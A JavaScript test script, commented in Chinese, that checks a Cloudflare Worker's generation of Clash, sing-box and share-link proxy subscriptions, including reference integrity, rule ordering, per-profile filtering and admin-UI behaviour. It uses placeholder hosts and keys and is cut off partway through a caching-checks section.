const fs = require('fs')
const yaml = (() => { try { return require('js-yaml') } catch { return null } })()
global.addEventListener = () => {}
global.crypto = require('crypto').webcrypto
global.btoa = s => Buffer.from(s, 'binary').toString('base64')
global.atob = s => Buffer.from(s, 'base64').toString('binary')
global.TextEncoder = TextEncoder
// 内存版 KV，让 apiRoute 能被真的调用 —— 增删改排这些行为契约靠正则扫源码是守不住的。
// get(key,'json') 必须照真实 KV 那样解析，否则 auth:secret 会带着引号回来，签名永远对不上。
const KV = {}
global.CONF = {
  get: async (k, type) => { const v = KV[k]; return v === undefined ? null : (type === 'json' ? JSON.parse(v) : v) },
  put: async (k, v) => { KV[k] = v },
  delete: async k => { delete KV[k] },
}
eval(fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8') +
  '\n;global.__t={genClash,genSB,genShare,parseProxyLine,REGIONS,JUNK,unquote,applyNaming,DEFAULT_POLICIES,PRESETS,policyDomains,resolveTarget,policyMembers,resolveTargets,targetList,DEFAULT_NODES,shareLink,adminHTML,aiPrimary,applyProfile,DEFAULT_PROFILES,profilePolicies,DEFAULT_SETTINGS,parseUserinfo,parseNotes,mergeMeta,JUNK,toBytes,splitFeed,looksBase64,b64decode,scrub,flagRegion,parseShareLine,parseBlockNode,parsePasted,feedParse,triesMsg,feedFormat,nestFlow,parseFlow,toSB,regionOf,apiRoute,hmac,sessionSecret,sha256,makeCookie,DEFAULT_NODES,resolveChains,chainLandingWarn,resolveTarget,contentDisposition,DEFAULT_DNS,DNS_GROUPS,shareToOwn,genSR,detectFmt,hashPassword,verifyPassword,safeEq,usageOf,renderSub,matchRules,groupMembers,matchHost,inCidr4,libRefs,handle,adminRoute,BACKUP_KEYS,recordHit,strictLost,sessCookie,ipBucket,loginGate,ruleSource,flowVal,cleanDomain,splitDomains,ruleName,sbPorts,ssPlugin,ownToSB,sbDnsServer,sbTransport,kvOut,parseSSBody,collectFlow,realityOk,cidrErr,directCidrs,cidrOf,CIDR_MIN,PRIVATE_NETS,openLine,openMembers,suffixGate,planRules,LOCAL_SUFFIX}')
const T = global.__t

let pass = 0, fail = 0
const ok = (c, m) => { c ? (pass++, console.log('  ✅ ' + m)) : (fail++, console.log('  ❌ ' + m)) }
const sec = t => console.log('\n── ' + t + ' ──')

// 构造节点集
const text = fs.readFileSync(require('path').join(__dirname,'fixture.yaml'), 'utf8')
const raw = []
for (const line of text.split('\n')) {
  const p = T.parseProxyLine(line)
  if (!p) continue
  if (/^(select|url-test|fallback|load-balance|relay)$/.test(p.type)) continue
  if (T.JUNK.test(p._name)) continue
  if (T.unquote(p.server || '') === '127.0.0.1') continue
  const hit = T.REGIONS.find(r => r.re.test(p._name))
  raw.push({ up: 'smjc01', upName: '示例机场', region: hit.key, raw: p._name, kv: p })
}
const up = T.applyNaming(raw, {}).filter(n => !n.off)
const P = T.DEFAULT_POLICIES, LIB = T.PRESETS
// 测试用的自有节点与站点设置（代码里已不含任何真实站点信息）
const OWN = { usV2:{name:'自建-A',type:'vless',s:'node.example.com',p:443,u:'11111111-2222-3333-4444-555555555555',sni:'www.bing.com',pk:'PUBKEYPLACEHOLDER00000000000000000000000000',sid:'0123456789abcdef',net:'tcp',flow:'xtls-rprx-vision'}, usH:{name:'自建-B',type:'hysteria2',s:'node.example.com',p:8443,ports:'50000-50020',u:'11111111-2222-3333-4444-555555555555',sni:'node.example.com',obfs:'salamander',opwd:'obfspass'} }
const SET = { domain:'sub.example.com', directDomains:['api.example.com'], directIPs:['203.0.113.10'] }

sec('1. 节点解析')
ok(up.length === 35, `解析 35 个节点（实际 ${up.length}）`)
ok(new Set(up.map(n => n.name)).size === up.length, '节点名无重复')

sec('2. Clash YAML')
const cy = T.genClash(false, up, P, LIB, OWN, SET)
let cd = null
try { cd = yaml.load(cy); ok(true, 'YAML 可解析') } catch (e) { ok(false, 'YAML 解析失败: ' + e.message) }
if (cd) {
  const names = cd.proxies.map(p => p.name)
  const groups = cd['proxy-groups'].map(g => g.name)
  const valid = new Set([...names, ...groups, 'DIRECT', 'REJECT'])
  ok(cd.proxies.length === 37, `proxies 37（实际 ${cd.proxies.length}）`)
  ok(new Set(names).size === names.length, 'proxies 无重名')
  ok(new Set(groups).size === groups.length, 'proxy-groups 无重名')

  let dangling = []
  cd['proxy-groups'].forEach(g => (g.proxies || []).forEach(x => { if (!valid.has(x)) dangling.push(`${g.name}→${x}`) }))
  ok(dangling.length === 0, '分组引用无悬空' + (dangling.length ? ': ' + dangling.slice(0,3) : ''))

  let badRule = []
  cd.rules.forEach(r => {
    const parts = r.split(','); const t = parts[parts.length - 1].trim()
    const target = t === 'no-resolve' ? parts[parts.length - 2].trim() : t
    if (!valid.has(target)) badRule.push(r)
  })
  ok(badRule.length === 0, '规则目标无悬空' + (badRule.length ? ': ' + badRule.slice(0,3) : ''))
  ok(cd.rules[cd.rules.length - 1].startsWith('MATCH,'), '最后一条是 MATCH 兜底')
  ok(cd.sniffer && cd.sniffer.enable === true, 'sniffer 已开启')
  const skip = (cd.sniffer['skip-domain'] || []).join(' ')
  ok(/bing\.com/.test(skip), 'sniffer 跳过 bing SNI，避免 Reality 被改写到真 Bing')
  ok(cd.dns['respect-rules'] === true, 'DNS respect-rules 已开启')
  const ownA = (cd.proxies || []).find(p => p.name === OWN.usV2.name)
  const ownB = (cd.proxies || []).find(p => p.name === OWN.usH.name)
  // 节点地址必须原样下发。曾经这里断言的是「走 directIPs[0]」，那个行为在加了
  // 第二台服务器后会让新节点连到第一台去，已经改掉。
  ok(ownA && ownA.server === OWN.usV2.s, '自有 VLESS 的服务器地址原样下发')
  ok(ownB && ownB.server === OWN.usH.s, '自有 Hy2 的服务器地址原样下发')

  // 规则优先级
  const idx = d => cd.rules.findIndex(r => r.startsWith(`DOMAIN-SUFFIX,${d},`))
  ok(idx('youtubei.googleapis.com') < idx('googleapis.com'), 'youtubei 先于 googleapis')
  ok(idx('youtube.com') < idx('google.com'), 'YouTube 先于 Google')
  ok(idx('ping0.cc') >= 0, 'ping0.cc 存在（出口验证用）')

  // strict 策略
  const ai = cd['proxy-groups'].find(g => g.name === '🤖 AI 服务')
  ok(ai && ai.proxies.length === 1, `AI 组 strict 生效，仅 1 个成员（实际 ${ai ? ai.proxies.length : 'N/A'}）`)
  ok(ai && ai.proxies[0] === OWN.usV2.name, 'AI 组指向自有 VLESS 节点')
  const yt = cd['proxy-groups'].find(g => g.name === '📺 YouTube')
  ok(yt && yt.proxies.length > 1 && yt.proxies[0] === '🇯🇵 日本', 'YouTube 组指向日本且有备选')
  const ap = cd['proxy-groups'].find(g => g.name === '🍎 Apple')
  ok(ap && ap.proxies[0] === 'DIRECT', 'Apple 组指向直连')
}

sec('3. Clash 黑名单模式')
try {
  const bd = yaml.load(T.genClash(true, up, P, LIB, OWN, SET))
  ok(bd.rules[bd.rules.length - 1] === 'MATCH,DIRECT', '黑名单模式兜底为 DIRECT')
} catch (e) { ok(false, '黑名单模式解析失败: ' + e.message) }

sec('4. sing-box JSON')
let sd = null
try { sd = JSON.parse(T.genSB(up, P, LIB, OWN, SET)); ok(true, 'JSON 可解析') } catch (e) { ok(false, 'JSON 失败: ' + e.message) }
if (sd) {
  const tags = new Set(sd.outbounds.map(o => o.tag))
  let miss = []
  sd.outbounds.forEach(o => (o.outbounds || []).forEach(x => { if (!tags.has(x)) miss.push(`${o.tag}→${x}`) }))
  sd.route.rules.forEach(r => { if (r.outbound && !tags.has(r.outbound)) miss.push(`rule→${r.outbound}`) })
  if (sd.route.final && !tags.has(sd.route.final)) miss.push('final→' + sd.route.final)
  ok(miss.length === 0, 'outbound 引用完整' + (miss.length ? ': ' + miss.slice(0,3) : ''))
  ok(tags.has('direct-out') && tags.has('block-out'), 'direct-out / block-out 均已定义')
  const aiSb = sd.outbounds.find(o => o.tag === '🤖 AI 服务')
  ok(aiSb && aiSb.outbounds.length === 1, 'sing-box AI 组同样 strict')
  const apSb = sd.outbounds.find(o => o.tag === '🍎 Apple')
  ok(apSb && apSb.outbounds[0] === 'direct-out', 'Apple 组 DIRECT 已映射为 direct-out')
  const ri = d => sd.route.rules.findIndex(r => (r.domain_suffix || []).includes(d))
  ok(ri('youtubei.googleapis.com') < ri('googleapis.com'), 'sing-box 中 youtubei 先于 googleapis')
  ok(sd.dns.servers.some(s => s.tag === 'dns-remote' && s.detour === OWN.usV2.name), 'DNS 走代理出口')
}

sec('5. 分享链接（v2rayN / base64）')
const b64 = T.genShare(up, OWN)
let links = []
try {
  links = Buffer.from(b64, 'base64').toString('utf8').split('\n').filter(Boolean)
  ok(true, 'base64 可解码')
} catch (e) { ok(false, 'base64 解码失败') }
ok(links.length === 37, `链接数 37（实际 ${links.length}）`)
const schemes = [...new Set(links.map(l => l.split('://')[0]))]
ok(schemes.every(s => ['vless','hysteria2','trojan','anytls','ss','vmess'].includes(s)), '协议头合法: ' + schemes.join(','))
let badUrl = links.filter(l => { try { new URL(l); return false } catch { return true } })
ok(badUrl.length === 0, '所有链接可被 URL 解析' + (badUrl.length ? ': ' + badUrl[0] : ''))
const vl = links.find(l => l.startsWith('vless://'))
ok(vl && vl.includes('security=reality') && vl.includes('pbk=') && vl.includes('sid='), 'VLESS 含 Reality 参数')
// vmess 的名字在 base64 JSON 的 ps 字段里，按规范就没有 # 锚点，不能一刀切要求
const noName = links.filter(l => {
  if (!l.startsWith('vmess://')) return !l.includes('#')
  try { return !JSON.parse(Buffer.from(l.slice(8), 'base64').toString('utf8')).ps } catch (e) { return true }
})
ok(noName.length === 0, '所有链接都带得出名称' + (noName.length ? ': ' + noName[0].slice(0, 40) : ''))
// 上游的 vless / vmess 以前整条导不出来，导出的那些也丢了传输层参数
const upWs = links.find(l => l.startsWith('vless://') && l.includes('type=ws'))
ok(upWs && /[?&]path=/.test(upWs) && /[?&]host=/.test(upWs), '上游 VLESS+ws 带出 path 与 Host')
const upVmess = links.find(l => l.startsWith('vmess://'))
let vmj = null
try { vmj = JSON.parse(Buffer.from(upVmess.slice(8), 'base64').toString('utf8')) } catch (e) {}
ok(vmj && vmj.net === 'ws' && vmj.path === '/vm' && vmj.host === 'example.invalid' && vmj.tls === 'tls',
  'VMess 带出 ws 传输层与 tls' + (vmj ? '' : '（解析失败）'))

sec('6. 目标解析与边界')
ok(T.resolveTarget('direct', [], OWN) === 'DIRECT', 'direct → DIRECT')
ok(T.resolveTarget('reject', [], OWN) === 'REJECT', 'reject → REJECT')
ok(T.resolveTarget('own:usV2', [], OWN) === OWN.usV2.name, 'own:usV2 → 节点名')
ok(T.resolveTarget('region:jp', ['jp'], OWN) === '🇯🇵 日本', 'region:jp（有节点）→ 地区组')
ok(T.resolveTarget('region:jp', [], OWN) === '🚀 节点选择', 'region:jp（无节点）→ 回退，不产生悬空')
ok(T.resolveTarget('own:notexist', [], OWN) === '🚀 节点选择', '不存在的自有节点 → 回退')
ok(T.resolveTarget('garbage', [], OWN) === '🚀 节点选择', '非法 target → 回退')

sec('7. 域名合并与去重')
const merged = T.policyDomains({ presets: ['ai', 'aitest'], domains: ['ai.test', 'AI.TEST', ' ping0.cc '] }, LIB)
ok(new Set(merged).size === merged.length, '合并后无重复')
ok(merged.includes('ai.test') && !merged.includes('AI.TEST'), '大小写归一')
ok(merged.filter(d => d === 'ping0.cc').length === 1, '与预置集重复的域名只保留一次')

sec('8. 空数据边界')
try {
  const e1 = yaml.load(T.genClash(false, [], P, LIB, OWN, SET))
  ok(e1.proxies.length === 2, '无机场节点时仍输出 2 个自有节点')
  const g = e1['proxy-groups'].find(x => x.name === '📺 YouTube')
  ok(g && !g.proxies.includes(undefined), 'YouTube 组在无日本节点时不产生 undefined')
  const valid2 = new Set([...e1.proxies.map(p => p.name), ...e1['proxy-groups'].map(x => x.name), 'DIRECT', 'REJECT'])
  let d2 = []
  e1['proxy-groups'].forEach(x => (x.proxies || []).forEach(y => { if (!valid2.has(y)) d2.push(`${x.name}→${y}`) }))
  ok(d2.length === 0, '空节点场景无悬空引用' + (d2.length ? ': ' + d2.slice(0,3) : ''))
  const s2 = JSON.parse(T.genSB([], P, LIB, OWN, SET))
  const t2 = new Set(s2.outbounds.map(o => o.tag))
  let m2 = []
  s2.outbounds.forEach(o => (o.outbounds || []).forEach(x => { if (!t2.has(x)) m2.push(`${o.tag}→${x}`) }))
  ok(m2.length === 0, 'sing-box 空节点场景无悬空' + (m2.length ? ': ' + m2.slice(0,3) : ''))
  ok(T.genShare([], OWN).length > 0, '空机场时分享链接仍有自有节点')
} catch (e) { ok(false, '空数据场景异常: ' + e.message) }

sec('9. 策略全禁用')
try {
  const off = P.map(p => ({ ...p, enabled: false }))
  const od = yaml.load(T.genClash(false, up, off, LIB, OWN, SET))
  ok(od.rules.length > 0 && od.rules[od.rules.length - 1].startsWith('MATCH'), '全禁用时仍有基础规则与兜底')
  ok(od['proxy-groups'].length >= 2, '全禁用时仍保留节点选择组')
} catch (e) { ok(false, '全禁用场景异常: ' + e.message) }


sec('10. 管理端 UI 静态检查')
{
  const ui = T.adminHTML(true, true)
  // 入场/退场必须是不同的 animation-name，否则浏览器不重启动画，
  // animationend 不触发，弹窗遮罩会永久残留把页面卡死。
  const anim = sel => (ui.match(new RegExp(sel.replace(/[.*+?^${}()|[\]\\]/g,'\\$&') + '\\{[^}]*animation:\\s*([A-Za-z0-9_-]+)')) || [])[1]
  const bdIn = anim('.bd'), bdOut = anim('.bd.out')
  const mdIn = anim('.md'), mdOut = anim('.bd.out .md')
  ok(bdIn && bdOut && bdIn !== bdOut, `遮罩入场/退场动画名不同（${bdIn} vs ${bdOut}）`)
  ok(mdIn && mdOut && mdIn !== mdOut, `面板入场/退场动画名不同（${mdIn} vs ${mdOut}）`)
  ok(!/animation:\s*(\w+)[^;]*reverse/.test(ui), '未使用 reverse 复用同名动画')
  // 关闭路径必须有超时兜底，动画被禁用时也要能移除
  ok(/setTimeout\(done,\s*\d+\)/.test(ui), '弹窗关闭有超时兜底')
  ok(ui.includes('toasts') && /setTimeout\(\(\) => el\.remove\(\),\s*\d+\)/.test(ui), 'toast 移除有超时兜底')
  ok(!/onclick="[^"]*confirm\(/.test(ui) && !ui.includes('window.confirm'), '无原生 confirm')
  // 下拉遮挡曾用 .card.front 抬升卡片层级来解，但那只对付得了兄弟卡片相互遮挡；
  // 弹窗里的 overflow:auto 会直接裁掉面板，抬多高都没用。现改为展开时挪到 body
  // 用 fixed 定位，两种情形一并解决 —— 详见「下拉面板脱离滚动容器」一节。
  ok(ui.includes('document.body.appendChild(pop)'), '下拉展开时脱离原容器')
  // 同一标签写两个 style，后者会被浏览器静默丢弃
  ok(!/<[^>]+style="[^"]*"[^>]*style="/.test(ui), '无重复 style 属性')
  // 拖拽须实时让位而非 drop 时才换位；FLIP 负责位移动画
  ok(ui.includes('list.insertBefore(src, ref)') && ui.includes('ondragover'), '拖拽在 dragover 阶段实时让位')
  ok(/const flip = \(mutate\)/.test(ui) && ui.includes('getBoundingClientRect'), '存在 FLIP 位移动画')
  ok(ui.includes('persistOrder'), '落定后才回写顺序，拖动过程不反复保存')
  ok(ui.includes("grip.addEventListener('mousedown'"), '仅手柄可发起拖动')
  // 开关必须就地更新，重渲染会让整列表重播入场动画造成跳动
  ok(ui.includes('function paintSwitch'), '开关就地更新而非重建列表')
  ok(!/onclick="toggle\('[^']*',[^,)]*\)"/.test(ui), '节点开关调用点已传 this')
  ok(!/\.pol\.over\{/.test(ui), '旧的 .over 边框提示已移除')
  // 「都不选」必须是可达状态，不能在清空时自动跳回「全部」
  ok(!ui.includes("if (!box.querySelector('.chip.on')) allc.classList.add('on')"), '多选不再强制回落到「全部」')
  ok(ui.includes('function paintChips'), '多选有三态状态提示')
  ok(ui.includes('不包含任何'), '「都不选」有明确文案提示')
}


sec('11. 自有节点可配置')
{
  // 自定义单节点：换名换协议，配置应完整透传
  const custom = { myjp: { name:'东京自建', type:'hysteria2', s:'jp.example.com', p:8443, u:'pass123', sni:'jp.example.com', obfs:'salamander', opwd:'ob123', ports:'40000-40010' } }
  const pol2 = [{ id:'ai', name:'🤖 AI', target:'own:myjp', strict:true, enabled:true, presets:['ai'], domains:[], keywords:[], processes:[] }]
  const d = yaml.load(T.genClash(false, up, pol2, LIB, custom, SET))
  const names = d.proxies.map(x => x.name)
  ok(names.includes('东京自建') && !names.includes('美西-AI-Vision'), '自定义节点替换了默认节点')
  const node = d.proxies.find(x => x.name === '东京自建')
  ok(node.type === 'hysteria2' && node.ports === '40000-40010', 'Hysteria2 端口跳跃透传')
  const g = d['proxy-groups'].find(x => x.name === '🤖 AI')
  ok(g && g.proxies.length === 1 && g.proxies[0] === '东京自建', 'strict 策略指向自定义节点')

  const sb = JSON.parse(T.genSB(up, pol2, LIB, custom, SET))
  const tags = new Set(sb.outbounds.map(o => o.tag))
  let m = []
  sb.outbounds.forEach(o => (o.outbounds||[]).forEach(x => { if(!tags.has(x)) m.push(x) }))
  ok(m.length === 0, 'sing-box 自定义节点无悬空引用')
  ok(sb.dns.servers.find(x => x.tag === 'dns-remote').detour === '东京自建', 'DNS detour 跟随自有节点')

  // 自有节点全空：不能生成指向不存在 outbound 的 detour
  ok(T.aiPrimary({}) === '🚀 节点选择', '无自有节点时 aiPrimary 回退')
  const sb0 = JSON.parse(T.genSB(up, P, LIB, {}, SET))
  const t0 = new Set(sb0.outbounds.map(o => o.tag))
  ok(t0.has(sb0.dns.servers.find(x => x.tag === 'dns-remote').detour), '空自有节点时 DNS detour 仍指向存在的 outbound')
  const d0 = yaml.load(T.genClash(false, up, P, LIB, {}, SET))
  const v0 = new Set([...d0.proxies.map(x=>x.name), ...d0['proxy-groups'].map(x=>x.name), 'DIRECT','REJECT'])
  let dg = []
  d0['proxy-groups'].forEach(x => (x.proxies||[]).forEach(y => { if(!v0.has(y)) dg.push(y) }))
  ok(dg.length === 0, '空自有节点时 Clash 无悬空引用')

  // 多节点：分享链接数量随配置变化
  const two = { a:{name:'A',type:'vless',s:'a.com',p:443,u:'u1',sni:'s',pk:'p',sid:'1',net:'tcp',flow:'xtls-rprx-vision'},
                b:{name:'B',type:'hysteria2',s:'b.com',p:8443,u:'u2',sni:'s',obfs:'salamander',opwd:'o'} }
  const links = Buffer.from(T.genShare([], two), 'base64').toString('utf8').split('\n').filter(Boolean)
  ok(links.length === 2, `分享链接数跟随自有节点（${links.length}）`)
  ok(links[0].startsWith('vless://') && links[1].startsWith('hysteria2://'), '两种协议链接均正确生成')
}


sec('12. 多订阅档案')
{
  const own2 = { a:{name:'节点A',type:'vless',s:'a.com',p:443,u:'u',sni:'s',pk:'p',sid:'1',net:'tcp',flow:'xtls-rprx-vision'},
                 b:{name:'节点B',type:'hysteria2',s:'b.com',p:8443,u:'u2',sni:'s',obfs:'salamander',opwd:'o'} }
  const pol2 = [
    { id:'ai',    name:'AI',    target:'own:a', strict:true,  enabled:true, presets:['ai'],   domains:[], keywords:[], processes:[] },
    { id:'media', name:'流媒体', target:'all',   strict:false, enabled:true, presets:['media'],domains:[], keywords:[], processes:[] }
  ]

  // 全量档案
  const full = { own:'all', ups:'all', regions:'all', pols:'all' }
  const rf = T.applyProfile(full, own2, up, pol2)
  ok(Object.keys(rf.own).length === 2 && rf.up.length === up.length && rf.policies.length === 2, 'all 档案不裁剪任何内容')

  // 只保留一个自有节点 + 只保留日本地区 + 只保留一条策略
  const slim = { own:['a'], ups:'all', regions:['jp'], pols:['ai'] }
  const rs = T.applyProfile(slim, own2, up, pol2)
  ok(Object.keys(rs.own).length === 1 && rs.own.a, '自有节点白名单生效')
  ok(rs.up.length > 0 && rs.up.every(n => n.region === 'jp'), `地区白名单生效（保留 ${rs.up.length} 个日本节点）`)
  ok(rs.policies.length === 1 && rs.policies[0].id === 'ai', '策略白名单生效')

  // 裁剪后的配置仍须自洽：流媒体策略被裁掉，不能残留指向它的规则
  const d = yaml.load(T.genClash(false, rs.up, rs.policies, LIB, rs.own, SET))
  const gn = new Set(d['proxy-groups'].map(g => g.name))
  ok(!gn.has('流媒体'), '被裁掉的策略不再生成分组')
  ok(!d.rules.some(r => r.endsWith(',流媒体')), '被裁掉的策略不再生成规则')
  const valid = new Set([...d.proxies.map(x=>x.name), ...gn, 'DIRECT','REJECT'])
  let dang = []
  d['proxy-groups'].forEach(g => (g.proxies||[]).forEach(x => { if(!valid.has(x)) dang.push(x) }))
  d.rules.forEach(r => { const t = r.split(',').pop().trim(); if (t!=='no-resolve' && !valid.has(t)) dang.push(r) })
  ok(dang.length === 0, '裁剪后无悬空引用' + (dang.length ? ': ' + dang.slice(0,2) : ''))
  ok(d.proxies.every(x => x.name !== '节点B'), '未选中的自有节点不出现在 proxies')

  // 机场源白名单：给一个不存在的 id，应过滤掉所有机场节点但仍保留自有节点
  const noUp = T.applyProfile({ own:'all', ups:['nonexist'], regions:'all', pols:'all' }, own2, up, pol2)
  ok(noUp.up.length === 0 && Object.keys(noUp.own).length === 2, '机场白名单不匹配时只剩自有节点')
  const d2 = yaml.load(T.genClash(false, noUp.up, noUp.policies, LIB, noUp.own, SET))
  ok(d2.proxies.length === 2, '仅自有节点时配置仍可生成')
  const v2 = new Set([...d2.proxies.map(x=>x.name), ...d2['proxy-groups'].map(x=>x.name), 'DIRECT','REJECT'])
  let dg2 = []
  d2['proxy-groups'].forEach(g => (g.proxies||[]).forEach(x => { if(!v2.has(x)) dg2.push(x) }))
  ok(dg2.length === 0, '机场全被裁掉时无悬空引用')

  // 默认档案必须沿用现有 token，否则升级后老客户端全部掉线
  ok(T.DEFAULT_PROFILES.length === 1 && T.DEFAULT_PROFILES[0].enabled, '默认档案存在且启用')
  ok(T.DEFAULT_PROFILES[0].token === '', '默认档案 token 由部署时注入，代码里不硬编码')
  ok(T.DEFAULT_PROFILES[0].own === 'all' && T.DEFAULT_PROFILES[0].pols === 'all', '默认档案不裁剪，等价于升级前行为')
}


sec('13. 订阅专属分流策略')
{
  const own3 = { us:{name:'美西',type:'vless',s:'a.com',p:443,u:'u',sni:'s',pk:'p',sid:'1',net:'tcp',flow:'xtls-rprx-vision'} }
  const globalPols = [
    { id:'ai', name:'AI', target:'own:us', strict:true, enabled:true, presets:['ai'], domains:[], keywords:[], processes:[] }
  ]
  // 两份订阅：同名 AI 策略，一个指美西、一个指日本，域名也不同
  const pfA = { own:'all', ups:'all', regions:'all', pols:'all',
    policies:[{ id:'ai', name:'AI', target:'own:us', strict:true, enabled:true, presets:['ai'], domains:['a-only.com'], keywords:[], processes:[] }] }
  const pfB = { own:'all', ups:'all', regions:'all', pols:'all',
    policies:[{ id:'ai', name:'AI', target:'region:jp', strict:false, enabled:true, presets:[], domains:['b-only.com'], keywords:[], processes:[] }] }

  const rA = T.applyProfile(pfA, own3, up, globalPols)
  const rB = T.applyProfile(pfB, own3, up, globalPols)
  ok(rA.policies[0].target === 'own:us' && rB.policies[0].target === 'region:jp', '同名策略在两份订阅指向不同目标')

  const dA = yaml.load(T.genClash(false, rA.up, rA.policies, LIB, rA.own, SET))
  const dB = yaml.load(T.genClash(false, rB.up, rB.policies, LIB, rB.own, SET))
  const gA = dA['proxy-groups'].find(g => g.name === 'AI')
  const gB = dB['proxy-groups'].find(g => g.name === 'AI')
  ok(gA.proxies.length === 1 && gA.proxies[0] === '美西', '订阅A 的 AI 组 strict 指向美西')
  ok(gB.proxies[0] === '🇯🇵 日本' && gB.proxies.length > 1, '订阅B 的 AI 组指向日本且有备选')
  ok(dA.rules.some(r => r === 'DOMAIN-SUFFIX,a-only.com,AI') && !dA.rules.some(r => r.includes('b-only.com')), '订阅A 只含自己的域名')
  ok(dB.rules.some(r => r === 'DOMAIN-SUFFIX,b-only.com,AI') && !dB.rules.some(r => r.includes('a-only.com')), '订阅B 只含自己的域名')
  ok(dA.rules.some(r => r.includes('anthropic.com')) && !dB.rules.some(r => r.includes('anthropic.com')), '预置集引用差异生效（A 引用 ai 集，B 不引用）')

  // 继承模式：不带 policies 时回落全局
  const pfI = { own:'all', ups:'all', regions:'all', pols:'all', policies:'inherit' }
  const rI = T.applyProfile(pfI, own3, up, globalPols)
  ok(rI.policies.length === 1 && rI.policies[0].target === 'own:us', '继承模式回落到全局策略')
  ok(T.profilePolicies(pfI, globalPols) === globalPols, 'profilePolicies 继承时返回全局引用')
  ok(T.profilePolicies(pfA, globalPols)[0].domains[0] === 'a-only.com', 'profilePolicies 专属时返回自己的')

  // 继承 + pols 白名单裁剪仍然有效
  const twoG = [...globalPols, { id:'x', name:'X', target:'all', strict:false, enabled:true, presets:[], domains:['x.com'], keywords:[], processes:[] }]
  const rP = T.applyProfile({ own:'all', ups:'all', regions:'all', pols:['ai'], policies:'inherit' }, own3, up, twoG)
  ok(rP.policies.length === 1 && rP.policies[0].id === 'ai', '继承模式下 pols 白名单仍生效')

  // 专属策略里被停用的条目不应下发
  const pfOff = { own:'all', ups:'all', regions:'all', pols:'all',
    policies:[{ id:'ai', name:'AI', target:'own:us', strict:true, enabled:false, presets:['ai'], domains:[], keywords:[], processes:[] }] }
  ok(T.applyProfile(pfOff, own3, up, globalPols).policies.length === 0, '专属策略中已停用的条目被过滤')

  // 默认档案保持继承，升级后行为不变
  ok(T.DEFAULT_PROFILES[0].policies === 'inherit', '默认档案为继承模式')
}


sec('14. 订阅内容三态筛选')
{
  const own4 = { us:{name:'美西',type:'vless',s:'a.com',p:443,u:'u',sni:'s',pk:'p',sid:'1',net:'tcp',flow:'xtls-rprx-vision'} }
  const pol4 = [{ id:'m', name:'流媒体', target:'all', strict:false, enabled:true, presets:['media'], domains:[], keywords:[], processes:[] }]

  // 空数组 = 一个都不包含（给别人的订阅不带自建节点）
  const noOwn = T.applyProfile({ own:[], ups:'all', regions:'all', pols:'all' }, own4, up, pol4)
  ok(Object.keys(noOwn.own).length === 0, '自有节点空数组 = 一个都不包含')
  ok(noOwn.up.length === up.length, '清空自有节点不影响机场节点')

  const d = yaml.load(T.genClash(false, noOwn.up, noOwn.policies, LIB, noOwn.own, SET))
  ok(!d.proxies.some(x => x.name === '美西'), '自建节点确实未出现在订阅里')
  ok(d.proxies.length === up.length, `订阅只剩机场节点（${d.proxies.length}）`)
  const valid = new Set([...d.proxies.map(x=>x.name), ...d['proxy-groups'].map(x=>x.name), 'DIRECT','REJECT'])
  let dang = []
  d['proxy-groups'].forEach(g => (g.proxies||[]).forEach(x => { if(!valid.has(x)) dang.push(x) }))
  d.rules.forEach(r => { const t=r.split(',').pop().trim(); if(t!=='no-resolve' && !valid.has(t)) dang.push(r) })
  ok(dang.length === 0, '无自有节点时仍无悬空引用' + (dang.length ? ': ' + dang.slice(0,2) : ''))

  // sing-box 的 DNS detour 原本指向第一个自有节点，这里必须回退
  const sb = JSON.parse(T.genSB(noOwn.up, noOwn.policies, LIB, noOwn.own, SET))
  const tags = new Set(sb.outbounds.map(o => o.tag))
  ok(tags.has(sb.dns.servers.find(x => x.tag==='dns-remote').detour), '无自有节点时 DNS detour 仍指向存在的 outbound')

  // 三态互不混淆
  ok(T.applyProfile({own:'all',ups:'all',regions:'all',pols:'all'}, own4, up, pol4).own.us, "'all' 表示全部")
  ok(T.applyProfile({own:['us'],ups:'all',regions:'all',pols:'all'}, own4, up, pol4).own.us, '白名单表示指定')
  ok(!T.applyProfile({own:[],ups:'all',regions:'all',pols:'all'}, own4, up, pol4).own.us, '空数组表示都不选')

  // 只留自有节点、不要任何机场
  const noUp = T.applyProfile({ own:'all', ups:[], regions:'all', pols:'all' }, own4, up, pol4)
  ok(noUp.up.length === 0 && Object.keys(noUp.own).length === 1, '机场源清空后只剩自有节点')
}


sec('15. 加载路径与缓存策略')
{
  const src = fs.readFileSync(require('path').join(__dirname,'..','worker.js'), 'utf8')
  // 管理端的列表类接口一律不得同步触发上游拉取
  const polBlock = src.slice(src.indexOf("if (p === '/api/policies')"), src.indexOf("if (p === '/api/profiles')"))
  const prfBlock = src.slice(src.indexOf("if (p === '/api/profiles')"), src.indexOf("if (p === '/api/own')"))
  ok(!polBlock.includes('activeNodes('), '策略接口不触发上游拉取')
  ok(!prfBlock.includes('activeNodes('), '档案接口不触发上游拉取')
  ok(polBlock.includes('cachedNodes()') && prfBlock.includes('cachedNodes()'), '两者改用缓存读取')
  // 订阅输出与 state 走 SWR，过期时后台刷新而非同步等待
  ok(src.includes('async function swrNodes'), '存在 SWR 取节点函数')
  ok(/swrNodes\(event\)/.test(src), 'SWR 已被使用')
  ok(src.includes('event.waitUntil(loadNodes(true, event)'), '过期时在后台刷新')
  const handleBlock = src.slice(src.indexOf('async function handle(req, event)'), src.indexOf('// ---------- 管理端路由'))
  ok(!handleBlock.includes('activeNodes(false'), '订阅输出不再同步等待全量拉取')

  const ui = T.adminHTML(true, true)
  // 每个 tab 只拉自己需要的数据，且并行
  ok(ui.includes("if (TAB === 'sub' && !PRF)") && ui.includes("if ((TAB === 'pol' || TAB === 'lib') && !POL)"), '各 tab 精确加载')
  ok(!ui.includes("if (TAB !== 'node' && !POL)"), '订阅页不再连带加载策略数据')
  ok(ui.includes('await Promise.all(jobs)'), '多个接口并行请求')
  ok(ui.includes('function tabSkeleton'), '切 tab 有骨架反馈')
  ok(ui.includes("if (t === TAB) return"), '重复点击当前 tab 不重复渲染')
  // 只改 overrides 的操作不应清空整份 state
  ok(/const r = await api\('\/api\/node', \{key, name: v\}\)/.test(ui), '重命名本地同步而非整页重拉')
  ok(ui.includes('n.auto'), 'state 携带 auto 名称以便本地恢复自动命名')
  // 顶栏必须常驻做增量更新；整页 innerHTML 会让入场动画每次重播，表现为切 tab 时上方闪烁
  ok(ui.includes('function paintHeader'), '顶栏独立渲染')
  ok(ui.includes("document.getElementById('body').innerHTML ="), '只重建内容区')
  ok(ui.includes("hdr.querySelector('.lede').innerHTML"), '顶栏走增量更新而非重建')
